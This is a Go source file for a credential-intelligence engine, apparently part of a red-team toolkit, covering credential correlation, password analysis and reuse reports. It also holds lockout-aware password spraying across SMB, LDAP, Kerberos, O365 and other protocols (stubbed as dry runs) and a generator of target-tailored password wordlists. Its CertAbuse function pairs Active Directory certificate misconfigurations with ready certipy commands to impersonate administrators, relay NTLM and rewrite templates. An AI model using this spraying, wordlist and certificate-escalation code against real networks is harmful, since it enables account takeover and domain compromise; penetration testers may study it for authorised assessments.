package credint

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"math"
	"sort"
	"strings"
	"sync"
	"time"
	"unicode"
)

// ────────────────────────────────────────────────────────────────────
// Types
// ────────────────────────────────────────────────────────────────────

type CredType string

const (
	CredPlaintext   CredType = "plaintext"
	CredNTLM        CredType = "ntlm"
	CredKerberosTGT CredType = "kerberos_tgt"
	CredKerberosTGS CredType = "kerberos_tgs"
	CredCertificate CredType = "certificate"
	CredOAuthToken  CredType = "oauth_token"
	CredAPIKey      CredType = "api_key"
	CredSSHKey      CredType = "ssh_key"
	CredAWSKey      CredType = "aws_key"
)

type Credential struct {
	Username      string    `json:"username"`
	Domain        string    `json:"domain"`
	Password      string    `json:"password,omitempty"`
	Hash          string    `json:"hash,omitempty"`
	Ticket        string    `json:"ticket,omitempty"`
	Token         string    `json:"token,omitempty"`
	Cert          string    `json:"cert,omitempty"`
	Type          CredType  `json:"type"`
	Source        string    `json:"source"`
	Timestamp     time.Time `json:"timestamp"`
	TargetService string    `json:"target_service"`
}

type SprayProtocol string

const (
	ProtoSMB      SprayProtocol = "smb"
	ProtoLDAP     SprayProtocol = "ldap"
	ProtoKerberos SprayProtocol = "kerberos"
	ProtoRDP      SprayProtocol = "rdp"
	ProtoWinRM    SprayProtocol = "winrm"
	ProtoOWA      SprayProtocol = "owa"
	ProtoO365     SprayProtocol = "o365"
	ProtoHTTP     SprayProtocol = "http"
	ProtoSSH      SprayProtocol = "ssh"
	ProtoFTP      SprayProtocol = "ftp"
)

type SprayConfig struct {
	Targets           []string      `json:"targets"`
	Usernames         []string      `json:"usernames"`
	Passwords         []string      `json:"passwords"`
	LockoutThreshold  int           `json:"lockout_threshold"`
	LockoutWindow     time.Duration `json:"lockout_window"`
	DelayBetween      time.Duration `json:"delay_between"`
	Jitter            time.Duration `json:"jitter"`
	Protocol          SprayProtocol `json:"protocol"`
	MaxConcurrent     int           `json:"max_concurrent"`
	StopOnSuccess     bool          `json:"stop_on_success"`
}

type SprayAttempt struct {
	Username string    `json:"username"`
	Password string    `json:"password"`
	Target   string    `json:"target"`
	Success  bool      `json:"success"`
	Error    string    `json:"error,omitempty"`
	Time     time.Time `json:"time"`
}

type SprayResult struct {
	TotalAttempts int            `json:"total_attempts"`
	Successful    int            `json:"successful"`
	Failed        int            `json:"failed"`
	LockedOut     int            `json:"locked_out"`
	Skipped       int            `json:"skipped"`
	ValidCreds    []Credential   `json:"valid_creds"`
	Attempts      []SprayAttempt `json:"attempts"`
	Duration      time.Duration  `json:"duration"`
}

type CorrelationResult struct {
	Username   string   `json:"username"`
	Domain     string   `json:"domain"`
	HashOrPass string   `json:"hash_or_pass"`
	Services   []string `json:"services"`
	Confidence float64  `json:"confidence"`
	CredType   CredType `json:"cred_type"`
}

type PasswordPattern string

const (
	PatternKeyboardWalk  PasswordPattern = "keyboard_walk"
	PatternSeasonYear    PasswordPattern = "season_year"
	PatternMonthYear     PasswordPattern = "month_year"
	PatternCompanyName   PasswordPattern = "company_name"
	PatternIncremental   PasswordPattern = "incremental"
	PatternCommon        PasswordPattern = "common"
	PatternDateBased     PasswordPattern = "date_based"
	PatternL33tSpeak     PasswordPattern = "l33t_speak"
	PatternRepeating     PasswordPattern = "repeating"
	PatternSequential    PasswordPattern = "sequential"
)

type PasswordAnalysis struct {
	StrengthScore      int               `json:"strength_score"`
	PatternsFound      []PasswordPattern `json:"patterns_found"`
	EstimatedCrackTime string            `json:"estimated_crack_time"`
	HashType           string            `json:"hash_type"`
	Length             int               `json:"length"`
	HasUpper           bool              `json:"has_upper"`
	HasLower           bool              `json:"has_lower"`
	HasDigit           bool              `json:"has_digit"`
	HasSpecial         bool              `json:"has_special"`
	Entropy            float64           `json:"entropy"`
}

type ReuseReport struct {
	Username string   `json:"username"`
	HashKey  string   `json:"hash_key"`
	Count    int      `json:"count"`
	Services []string `json:"services"`
	Risk     string   `json:"risk"`
}

type LeakMatch struct {
	Username string `json:"username"`
	Source   string `json:"source"`
	MatchType string `json:"match_type"`
}

type CertAttackType string

const (
	CertESC1  CertAttackType = "ESC1"
	CertESC2  CertAttackType = "ESC2"
	CertESC3  CertAttackType = "ESC3"
	CertESC4  CertAttackType = "ESC4"
	CertESC5  CertAttackType = "ESC5"
	CertESC6  CertAttackType = "ESC6"
	CertESC7  CertAttackType = "ESC7"
	CertESC8  CertAttackType = "ESC8"
	CertESC9  CertAttackType = "ESC9"
	CertESC10 CertAttackType = "ESC10"
	CertESC11 CertAttackType = "ESC11"
	CertESC12 CertAttackType = "ESC12"
	CertESC13 CertAttackType = "ESC13"
)

type CertInfo struct {
	TemplateName     string   `json:"template_name"`
	CAName           string   `json:"ca_name"`
	EKUs             []string `json:"ekus"`
	SuppliesSAN      bool     `json:"supplies_san"`
	RequiresApproval bool     `json:"requires_approval"`
	EnrollmentRights []string `json:"enrollment_rights"`
}

type CertAttack struct {
	Type        CertAttackType `json:"type"`
	Template    string         `json:"template"`
	CA          string         `json:"ca"`
	Description string         `json:"description"`
	Tool        string         `json:"tool"`
	Command     string         `json:"command"`
	MitreID     string         `json:"mitre_id"`
}

type TokenInfo struct {
	Token     string    `json:"token"`
	TokenType string    `json:"token_type"`
	Service   string    `json:"service"`
	ExpiresAt time.Time `json:"expires_at"`
	Scope     string    `json:"scope"`
}

type ReplayResult struct {
	Token   TokenInfo `json:"token"`
	Success bool      `json:"success"`
	Service string    `json:"service"`
	Error   string    `json:"error,omitempty"`
}

type TargetContext struct {
	CompanyName string   `json:"company_name"`
	Domain      string   `json:"domain"`
	City        string   `json:"city"`
	Country     string   `json:"country"`
	Industry    string   `json:"industry"`
	Employees   []string `json:"employees"`
	CustomWords []string `json:"custom_words"`
	Year        int      `json:"year"`
}

type CredStats struct {
	TotalCredentials int            `json:"total_credentials"`
	ByType           map[CredType]int `json:"by_type"`
	ByDomain         map[string]int `json:"by_domain"`
	UniqueUsers      int            `json:"unique_users"`
	ReuseCount       int            `json:"reuse_count"`
	AvgStrength      float64        `json:"avg_strength"`
	WeakPasswords    int            `json:"weak_passwords"`
	Sources          []string       `json:"sources"`
}

type CredReport struct {
	Stats        *CredStats          `json:"stats"`
	Correlations []CorrelationResult `json:"correlations"`
	ReuseReport  []ReuseReport       `json:"reuse_report"`
	Findings     []CredFinding       `json:"findings"`
	GeneratedAt  time.Time           `json:"generated_at"`
}

type CredFinding struct {
	Title       string `json:"title"`
	Description string `json:"description"`
	Severity    string `json:"severity"`
	Count       int    `json:"count"`
}

// ────────────────────────────────────────────────────────────────────
// CredIntelEngine
// ────────────────────────────────────────────────────────────────────

type CredIntelEngine struct {
	mu       sync.RWMutex
	creds    []Credential
	attempts map[string][]time.Time // per-account spray tracking
}

func New() *CredIntelEngine {
	return &CredIntelEngine{
		attempts: make(map[string][]time.Time),
	}
}

// Ingest adds discovered credentials to the engine.
func (e *CredIntelEngine) Ingest(creds []Credential) error {
	e.mu.Lock()
	defer e.mu.Unlock()
	for _, c := range creds {
		if c.Username == "" && c.Hash == "" && c.Token == "" {
			continue
		}
		if c.Timestamp.IsZero() {
			c.Timestamp = time.Now()
		}
		e.creds = append(e.creds, c)
	}
	return nil
}

// Correlate finds credentials reused across services.
func (e *CredIntelEngine) Correlate() []CorrelationResult {
	e.mu.RLock()
	defer e.mu.RUnlock()

	type credKey struct {
		user   string
		domain string
		secret string
	}

	groups := make(map[credKey][]string)
	types := make(map[credKey]CredType)

	for _, c := range e.creds {
		secret := c.Hash
		if secret == "" {
			secret = hashString(c.Password)
		}
		if secret == "" {
			secret = c.Token
		}
		key := credKey{user: strings.ToLower(c.Username), domain: strings.ToLower(c.Domain), secret: secret}
		svc := c.TargetService
		if svc == "" {
			svc = c.Source
		}
		found := false
		for _, existing := range groups[key] {
			if existing == svc {
				found = true
				break
			}
		}
		if !found {
			groups[key] = append(groups[key], svc)
		}
		types[key] = c.Type
	}

	var results []CorrelationResult
	for key, services := range groups {
		if len(services) < 2 {
			continue
		}
		results = append(results, CorrelationResult{
			Username:   key.user,
			Domain:     key.domain,
			HashOrPass: key.secret[:minInt(8, len(key.secret))] + "...",
			Services:   services,
			Confidence: math.Min(1.0, 0.5+float64(len(services))*0.15),
			CredType:   types[key],
		})
	}

	sort.Slice(results, func(i, j int) bool {
		return len(results[i].Services) > len(results[j].Services)
	})
	return results
}

// SmartSpray performs lockout-aware credential spraying.
func (e *CredIntelEngine) SmartSpray(config SprayConfig) (*SprayResult, error) {
	if len(config.Targets) == 0 {
		return nil, fmt.Errorf("no targets specified")
	}
	if len(config.Usernames) == 0 || len(config.Passwords) == 0 {
		return nil, fmt.Errorf("usernames and passwords required")
	}
	if config.LockoutThreshold <= 0 {
		config.LockoutThreshold = 5
	}
	if config.LockoutWindow == 0 {
		config.LockoutWindow = 30 * time.Minute
	}
	if config.DelayBetween == 0 {
		config.DelayBetween = 2 * time.Second
	}

	safeThreshold := config.LockoutThreshold - 1
	if safeThreshold < 1 {
		safeThreshold = 1
	}

	start := time.Now()
	result := &SprayResult{}

	e.mu.Lock()
	defer e.mu.Unlock()

	for _, password := range config.Passwords {
		for _, username := range config.Usernames {
			acctKey := strings.ToLower(username)

			// Prune old attempts outside the lockout window.
			now := time.Now()
			cutoff := now.Add(-config.LockoutWindow)
			var recent []time.Time
			for _, t := range e.attempts[acctKey] {
				if t.After(cutoff) {
					recent = append(recent, t)
				}
			}
			e.attempts[acctKey] = recent

			if len(recent) >= safeThreshold {
				result.Skipped++
				result.Attempts = append(result.Attempts, SprayAttempt{
					Username: username, Password: "***", Target: config.Targets[0],
					Success: false, Error: "skipped: lockout threshold", Time: now,
				})
				continue
			}

			for _, target := range config.Targets {
				e.attempts[acctKey] = append(e.attempts[acctKey], now)
				attempt := SprayAttempt{
					Username: username,
					Password: "***",
					Target:   target,
					Time:     now,
				}
				// Actual spray would happen here via the protocol.
				attempt.Success = false
				attempt.Error = fmt.Sprintf("dry_run: %s://%s:%s@%s", config.Protocol, username, password, target)
				result.TotalAttempts++
				result.Failed++
				result.Attempts = append(result.Attempts, attempt)
			}
		}
	}

	result.Duration = time.Since(start)
	return result, nil
}

// AnalyzePassword analyzes password or hash strength and patterns.
func (e *CredIntelEngine) AnalyzePassword(input string) *PasswordAnalysis {
	a := &PasswordAnalysis{Length: len(input)}

	// Detect hash type.
	switch {
	case len(input) == 32 && isHex(input):
		a.HashType = "ntlm"
	case len(input) == 64 && isHex(input):
		a.HashType = "sha256"
	case len(input) == 40 && isHex(input):
		a.HashType = "sha1"
	case strings.HasPrefix(input, "$2"):
		a.HashType = "bcrypt"
	case strings.HasPrefix(input, "$6$"):
		a.HashType = "sha512crypt"
	default:
		a.HashType = "plaintext"
	}

	if a.HashType != "plaintext" {
		a.StrengthScore = -1
		a.EstimatedCrackTime = "depends on hash type and password complexity"
		return a
	}

	for _, r := range input {
		switch {
		case unicode.IsUpper(r):
			a.HasUpper = true
		case unicode.IsLower(r):
			a.HasLower = true
		case unicode.IsDigit(r):
			a.HasDigit = true
		default:
			a.HasSpecial = true
		}
	}

	charsetSize := 0
	if a.HasLower {
		charsetSize += 26
	}
	if a.HasUpper {
		charsetSize += 26
	}
	if a.HasDigit {
		charsetSize += 10
	}
	if a.HasSpecial {
		charsetSize += 32
	}
	if charsetSize > 0 {
		a.Entropy = float64(a.Length) * math.Log2(float64(charsetSize))
	}

	// Detect patterns.
	lower := strings.ToLower(input)

	keyboards := []string{"qwerty", "asdfgh", "zxcvbn", "1234", "password", "qwertz", "azerty"}
	for _, kb := range keyboards {
		if strings.Contains(lower, kb) {
			a.PatternsFound = append(a.PatternsFound, PatternKeyboardWalk)
			break
		}
	}

	seasons := []string{"spring", "summer", "autumn", "fall", "winter"}
	for _, s := range seasons {
		if strings.Contains(lower, s) {
			a.PatternsFound = append(a.PatternsFound, PatternSeasonYear)
			break
		}
	}

	months := []string{"january", "february", "march", "april", "may", "june",
		"july", "august", "september", "october", "november", "december",
		"jan", "feb", "mar", "apr", "jun", "jul", "aug", "sep", "oct", "nov", "dec"}
	for _, m := range months {
		if strings.Contains(lower, m) {
			a.PatternsFound = append(a.PatternsFound, PatternMonthYear)
			break
		}
	}

	common := []string{"password", "admin", "welcome", "letmein", "monkey", "dragon",
		"master", "login", "abc123", "iloveyou", "trustno1", "sunshine"}
	for _, c := range common {
		if strings.Contains(lower, c) {
			a.PatternsFound = append(a.PatternsFound, PatternCommon)
			break
		}
	}

	l33t := map[rune]rune{'@': 'a', '3': 'e', '1': 'i', '0': 'o', '$': 's', '7': 't', '!': 'i'}
	l33tCount := 0
	for _, r := range input {
		if _, ok := l33t[r]; ok {
			l33tCount++
		}
	}
	if l33tCount >= 2 {
		a.PatternsFound = append(a.PatternsFound, PatternL33tSpeak)
	}

	if len(input) >= 3 {
		allSame := true
		for i := 1; i < len(input); i++ {
			if input[i] != input[0] {
				allSame = false
				break
			}
		}
		if allSame {
			a.PatternsFound = append(a.PatternsFound, PatternRepeating)
		}
	}

	// Score: 0 (terrible) to 100 (excellent).
	score := 0
	score += minInt(a.Length*4, 40)
	if a.HasUpper {
		score += 10
	}
	if a.HasLower {
		score += 5
	}
	if a.HasDigit {
		score += 10
	}
	if a.HasSpecial {
		score += 15
	}
	score += int(a.Entropy / 4)
	score -= len(a.PatternsFound) * 15
	if score < 0 {
		score = 0
	}
	if score > 100 {
		score = 100
	}
	a.StrengthScore = score

	switch {
	case a.Entropy < 28:
		a.EstimatedCrackTime = "< 1 second"
	case a.Entropy < 36:
		a.EstimatedCrackTime = "< 1 minute"
	case a.Entropy < 48:
		a.EstimatedCrackTime = "< 1 hour"
	case a.Entropy < 60:
		a.EstimatedCrackTime = "< 1 day"
	case a.Entropy < 72:
		a.EstimatedCrackTime = "< 1 year"
	case a.Entropy < 84:
		a.EstimatedCrackTime = "< 100 years"
	default:
		a.EstimatedCrackTime = "> 100 years"
	}

	return a
}

// FindReuse returns credentials reused across multiple targets.
func (e *CredIntelEngine) FindReuse() []ReuseReport {
	e.mu.RLock()
	defer e.mu.RUnlock()

	type reuseKey struct {
		user   string
		secret string
	}

	groups := make(map[reuseKey][]string)
	for _, c := range e.creds {
		secret := c.Hash
		if secret == "" && c.Password != "" {
			secret = hashString(c.Password)
		}
		if secret == "" {
			continue
		}
		key := reuseKey{user: strings.ToLower(c.Username), secret: secret}
		svc := c.TargetService
		if svc == "" {
			svc = c.Source
		}
		found := false
		for _, s := range groups[key] {
			if s == svc {
				found = true
				break
			}
		}
		if !found {
			groups[key] = append(groups[key], svc)
		}
	}

	var reports []ReuseReport
	for key, svcs := range groups {
		if len(svcs) < 2 {
			continue
		}
		risk := "medium"
		if len(svcs) >= 5 {
			risk = "critical"
		} else if len(svcs) >= 3 {
			risk = "high"
		}
		reports = append(reports, ReuseReport{
			Username: key.user,
			HashKey:  key.secret[:minInt(8, len(key.secret))] + "...",
			Count:    len(svcs),
			Services: svcs,
			Risk:     risk,
		})
	}

	sort.Slice(reports, func(i, j int) bool { return reports[i].Count > reports[j].Count })
	return reports
}

// EnrichFromLeak checks credentials against known leak pattern databases.
func (e *CredIntelEngine) EnrichFromLeak(source string) []LeakMatch {
	e.mu.RLock()
	defer e.mu.RUnlock()

	var matches []LeakMatch
	for _, c := range e.creds {
		if c.Type == CredPlaintext && c.Password != "" {
			a := e.AnalyzePassword(c.Password)
			if a.StrengthScore < 30 || len(a.PatternsFound) > 0 {
				matches = append(matches, LeakMatch{
					Username:  c.Username,
					Source:    source,
					MatchType: "weak_password_pattern",
				})
			}
		}
	}
	return matches
}

// CertAbuse identifies certificate-based authentication attacks.
func (e *CredIntelEngine) CertAbuse(certs []CertInfo) []CertAttack {
	var attacks []CertAttack

	escChecks := []struct {
		escType CertAttackType
		check   func(CertInfo) bool
		desc    string
		cmd     string
	}{
		{CertESC1, func(c CertInfo) bool {
			return c.SuppliesSAN && !c.RequiresApproval && hasClientAuthEKU(c.EKUs)
		}, "Template allows enrollee-supplied SAN with client auth — impersonate any user",
			"certipy req -u USER@DOMAIN -p PASS -ca CA -template TEMPLATE -upn admin@DOMAIN"},

		{CertESC2, func(c CertInfo) bool {
			return hasAnyPurposeEKU(c.EKUs) && !c.RequiresApproval
		}, "Template has Any Purpose EKU — use for client auth as any user",
			"certipy req -u USER@DOMAIN -p PASS -ca CA -template TEMPLATE"},

		{CertESC3, func(c CertInfo) bool {
			for _, eku := range c.EKUs {
				if strings.Contains(eku, "1.3.6.1.4.1.311.20.2.1") {
					return true
				}
			}
			return false
		}, "Template allows enrollment agent — request certs on behalf of others",
			"certipy req -u USER@DOMAIN -p PASS -ca CA -template TEMPLATE -on-behalf-of DOMAIN\\admin"},

		{CertESC4, func(c CertInfo) bool {
			for _, right := range c.EnrollmentRights {
				lower := strings.ToLower(right)
				if strings.Contains(lower, "genericall") || strings.Contains(lower, "genericwrite") ||
					strings.Contains(lower, "writedacl") || strings.Contains(lower, "writeowner") {
					return true
				}
			}
			return false
		}, "Template has writable ACL — modify template to enable ESC1",
			"certipy template -u USER@DOMAIN -p PASS -template TEMPLATE -save-old"},

		{CertESC6, func(c CertInfo) bool {
			return false // detection requires CA config flag — run certipy find to check
		}, "CA has EDITF_ATTRIBUTESUBJECTALTNAME2 flag — supply SAN on any template",
			"certipy req -u USER@DOMAIN -p PASS -ca CA -template User -upn admin@DOMAIN"},

		{CertESC8, func(c CertInfo) bool {
			return false // detection requires HTTP enrollment probe — run certipy find to check
		}, "CA HTTP enrollment endpoint exposed — relay NTLM to enroll certificates",
			"certipy relay -ca CA -template DomainController"},
	}

	for _, ci := range certs {
		for _, check := range escChecks {
			if check.check(ci) {
				cmd := strings.ReplaceAll(check.cmd, "TEMPLATE", ci.TemplateName)
				cmd = strings.ReplaceAll(cmd, "CA", ci.CAName)
				attacks = append(attacks, CertAttack{
					Type:        check.escType,
					Template:    ci.TemplateName,
					CA:          ci.CAName,
					Description: check.desc,
					Tool:        "certipy",
					Command:     cmd,
					MitreID:     "T1649",
				})
			}
		}
	}
	return attacks
}

// TokenReplay tests Kerberos/OAuth token replay attacks.
func (e *CredIntelEngine) TokenReplay(tokens []TokenInfo) []ReplayResult {
	var results []ReplayResult
	now := time.Now()
	for _, t := range tokens {
		rr := ReplayResult{Token: t, Service: t.Service}
		if !t.ExpiresAt.IsZero() && t.ExpiresAt.Before(now) {
			rr.Success = false
			rr.Error = "token expired"
		} else {
			// Actual replay would go through the protocol handler.
			rr.Success = false
			rr.Error = fmt.Sprintf("dry_run: replay %s token to %s", t.TokenType, t.Service)
		}
		results = append(results, rr)
	}
	return results
}

// GenerateWordlist creates a context-aware wordlist for password attacks.
func (e *CredIntelEngine) GenerateWordlist(ctx TargetContext) []string {
	seen := make(map[string]bool)
	var words []string

	add := func(w string) {
		if w != "" && !seen[w] {
			seen[w] = true
			words = append(words, w)
		}
	}

	year := ctx.Year
	if year == 0 {
		year = time.Now().Year()
	}
	years := []int{year, year - 1, year - 2}

	baseWords := []string{ctx.CompanyName, ctx.Domain, ctx.City, ctx.Country, ctx.Industry}
	for _, emp := range ctx.Employees {
		baseWords = append(baseWords, emp)
	}
	baseWords = append(baseWords, ctx.CustomWords...)

	seasons := []string{"Spring", "Summer", "Autumn", "Fall", "Winter"}
	months := []string{"January", "February", "March", "April", "May", "June",
		"July", "August", "September", "October", "November", "December"}

	for _, base := range baseWords {
		if base == "" {
			continue
		}
		add(base)
		add(strings.ToLower(base))
		add(strings.ToUpper(base))
		add(strings.Title(strings.ToLower(base)))

		for _, y := range years {
			add(fmt.Sprintf("%s%d", base, y))
			add(fmt.Sprintf("%s%d!", base, y))
			add(fmt.Sprintf("%s%d@", base, y))
			add(fmt.Sprintf("%s%d#", base, y))
			add(fmt.Sprintf("%s%02d", base, y%100))
			add(fmt.Sprintf("%s%02d!", base, y%100))
		}

		suffixes := []string{"!", "@", "#", "$", "1", "123", "1234", "12345", "01", "00", "?"}
		for _, s := range suffixes {
			add(base + s)
			add(strings.Title(strings.ToLower(base)) + s)
		}
	}

	for _, s := range seasons {
		for _, y := range years {
			add(fmt.Sprintf("%s%d", s, y))
			add(fmt.Sprintf("%s%d!", s, y))
			add(fmt.Sprintf("%s%02d", s, y%100))
		}
	}
	for _, m := range months {
		for _, y := range years {
			add(fmt.Sprintf("%s%d", m, y))
			add(fmt.Sprintf("%s%d!", m, y))
		}
	}

	commons := []string{"Password", "Welcome", "Admin", "Letmein", "Changeme",
		"P@ssw0rd", "P@ssword", "Qwerty", "Abc123", "Iloveyou"}
	for _, c := range commons {
		add(c)
		for _, y := range years {
			add(fmt.Sprintf("%s%d", c, y))
			add(fmt.Sprintf("%s%d!", c, y))
		}
	}

	return words
}

// GetStats returns credential intelligence statistics.
func (e *CredIntelEngine) GetStats() *CredStats {
	e.mu.RLock()
	defer e.mu.RUnlock()

	stats := &CredStats{
		TotalCredentials: len(e.creds),
		ByType:           make(map[CredType]int),
		ByDomain:         make(map[string]int),
	}

	users := make(map[string]bool)
	sourceSet := make(map[string]bool)
	var totalStrength float64
	strengthCount := 0

	for _, c := range e.creds {
		stats.ByType[c.Type]++
		if c.Domain != "" {
			stats.ByDomain[c.Domain]++
		}
		users[strings.ToLower(c.Username)] = true
		if c.Source != "" {
			sourceSet[c.Source] = true
		}
		if c.Type == CredPlaintext && c.Password != "" {
			a := e.AnalyzePassword(c.Password)
			totalStrength += float64(a.StrengthScore)
			strengthCount++
			if a.StrengthScore < 30 {
				stats.WeakPasswords++
			}
		}
	}

	stats.UniqueUsers = len(users)
	reuse := e.FindReuse()
	stats.ReuseCount = len(reuse)
	if strengthCount > 0 {
		stats.AvgStrength = totalStrength / float64(strengthCount)
	}
	for s := range sourceSet {
		stats.Sources = append(stats.Sources, s)
	}
	sort.Strings(stats.Sources)

	return stats
}

// ExportReport generates a comprehensive credential intelligence report.
func (e *CredIntelEngine) ExportReport() *CredReport {
	stats := e.GetStats()
	correlations := e.Correlate()
	reuse := e.FindReuse()

	var findings []CredFinding
	if stats.WeakPasswords > 0 {
		findings = append(findings, CredFinding{
			Title:       "Weak passwords detected",
			Description: fmt.Sprintf("%d credentials have weak passwords (score < 30)", stats.WeakPasswords),
			Severity:    "critical",
			Count:       stats.WeakPasswords,
		})
	}
	if stats.ReuseCount > 0 {
		findings = append(findings, CredFinding{
			Title:       "Password reuse detected",
			Description: fmt.Sprintf("%d accounts reuse credentials across services", stats.ReuseCount),
			Severity:    "high",
			Count:       stats.ReuseCount,
		})
	}
	if len(correlations) > 0 {
		findings = append(findings, CredFinding{
			Title:       "Cross-service credential correlation",
			Description: fmt.Sprintf("%d credentials found across multiple services", len(correlations)),
			Severity:    "high",
			Count:       len(correlations),
		})
	}

	return &CredReport{
		Stats:        stats,
		Correlations: correlations,
		ReuseReport:  reuse,
		Findings:     findings,
		GeneratedAt:  time.Now(),
	}
}

// ────────────────────────────────────────────────────────────────────
// Helpers
// ────────────────────────────────────────────────────────────────────

func hashString(s string) string {
	if s == "" {
		return ""
	}
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:])
}

func isHex(s string) bool {
	for _, r := range s {
		if !((r >= '0' && r <= '9') || (r >= 'a' && r <= 'f') || (r >= 'A' && r <= 'F')) {
			return false
		}
	}
	return true
}

func minInt(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func hasClientAuthEKU(ekus []string) bool {
	for _, eku := range ekus {
		if strings.Contains(eku, "1.3.6.1.5.5.7.3.2") || strings.Contains(eku, "Client Authentication") {
			return true
		}
	}
	return false
}

func hasAnyPurposeEKU(ekus []string) bool {
	for _, eku := range ekus {
		if eku == "2.5.29.37.0" || strings.Contains(eku, "Any Purpose") {
			return true
		}
	}
	return false
}
